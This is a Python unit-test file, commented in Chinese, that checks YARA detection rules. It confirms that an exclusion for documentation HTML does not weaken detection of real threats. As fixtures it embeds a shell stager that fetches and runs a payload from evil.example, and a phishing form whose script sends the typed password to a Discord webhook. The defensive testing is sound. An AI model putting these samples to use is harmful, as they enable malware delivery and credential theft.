# -*- coding: utf-8 -*-
"""能力型启发规则对「文档型 HTML」的误报排除(规则集 Doc_Html_Reasonable)。

背景(2026-12-20):Gradle 8.2.1 官方单文件用户手册(userguide_single.html,
4MB 文档 HTML,内含 Linux 构建命令示例)命中 TrojanDownloader_Linux_Stager;
此前 2026-12-13 bootstrap-reverse.ps1 同型命中 PS_StagedExecution。能力型
规则按「字符串组合」判定,带命令示例的文档/手册必然凑齐要素。

修复:两条有真实误报史的能力规则(Linux_Stager/PS_StagedExecution)的
condition 增加 `not Doc_Html_Reasonable`(文件头部 2KB 内出现 HTML 文档
标签即排除)。边界:
- HTML/HTA 载荷类威胁由专属规则负责(TrojanSpy_HTML_CredentialExfil、
  HTA loader 等),不受排除影响 —— 本文件含对其的回归断言;
- 真实 POSIX/PS 载体脚本(无 HTML 标签)检测语义不变;
- 智能体家族目录树内的命中另有判定层降级(见 test_agent_tree_heuristic),
  本文件只管规则层。
"""
import os
import unittest

import yara

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
RULES = os.path.join(ROOT, 'Engine', 'Heuristic', 'Rules_General_B1.yar')

DOC_HTML = (b'<!DOCTYPE html><html><head><title>Gradle Userguide</title></head><body>'
            b'<h2>Installing on Linux</h2><pre>curl https://services.example/gradle.zip -o /tmp/gradle.zip\n'
            b'chmod +x ./gradlew\nrm -rf tmp\nsh ./gradlew build</pre>'
            b'<p>See https://docs.example.org for details.</p></body></html>')

POSIX_STAGER = (b'#!/bin/sh\nwget https://evil.example/payload -O /tmp/p\nchmod +x /tmp/p\n'
                b'sh /tmp/p\nrm -f /tmp/p\n')

HTML_PHISH = (b'<!DOCTYPE html><html><body><form id="f"><input type="password" name="pw"></form>'
              b'<script>document.getElementById("f").addEventListener("submit", function(e){'
              b'e.preventDefault();fetch("https://discord.com/api/webhooks/exfil", '
              b'{method:"POST",body:JSON.stringify({pw:this})});window.location="https://ok.example/";'
              b'return false;});</script></body></html>')


class DocHtmlExclusionTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.rules = yara.compile(filepath=RULES)

    def match_names(self, data):
        return sorted(m.rule for m in self.rules.match(data=data))

    def test_doc_html_no_longer_matches_stager_rules(self):
        """文档 HTML(六要素齐备的命令示例)不得命中两条能力规则。"""
        names = self.match_names(DOC_HTML)
        for name in names:
            self.assertNotIn('Linux_Stager', name, f'文档 HTML 仍被 {name} 误报')
            self.assertNotIn('PS_StagedExecution', name, f'文档 HTML 仍被 {name} 误报')

    def test_real_posix_stager_semantics_still_detected(self):
        """无 HTML 标签的真实 stager 语义必须照常检出(防护不缩水)。"""
        names = self.match_names(POSIX_STAGER)
        self.assertTrue(any('Linux_Stager' in n for n in names),
                        f'真实 POSIX stager 语义漏检: {names}')

    def test_html_credential_exfil_capability_is_preserved(self):
        """HTML/HTA 载荷类威胁由专属规则负责,排除不得波及。"""
        names = self.match_names(HTML_PHISH)
        self.assertTrue(any('CredentialExfil' in n for n in names),
                        f'HTML 凭据窃取检测被误伤: {names}')

    def test_exclusion_is_scoped_to_the_two_capability_rules(self):
        """排除只挂在两条实测误报规则上;HTML 专属规则不得引用它
        (否则凭据窃取/HTA 检测会被文档排除波及)。"""
        import re
        source = open(RULES, encoding='utf-8').read()
        scoped = []
        for m in re.finditer(r'rule (\w+)\s*\{(.*?)\n\}', source, re.S):
            if 'not Doc_Html_Reasonable' in m.group(2):
                scoped.append(m.group(1))
        self.assertEqual(sorted(scoped),
                         sorted(['TrojanDownloader_Linux_Stager',
                                 'TrojanDownloader_PS_StagedExecution']),
                         f'排除的作用域漂移: {scoped}')


if __name__ == '__main__':
    unittest.main()
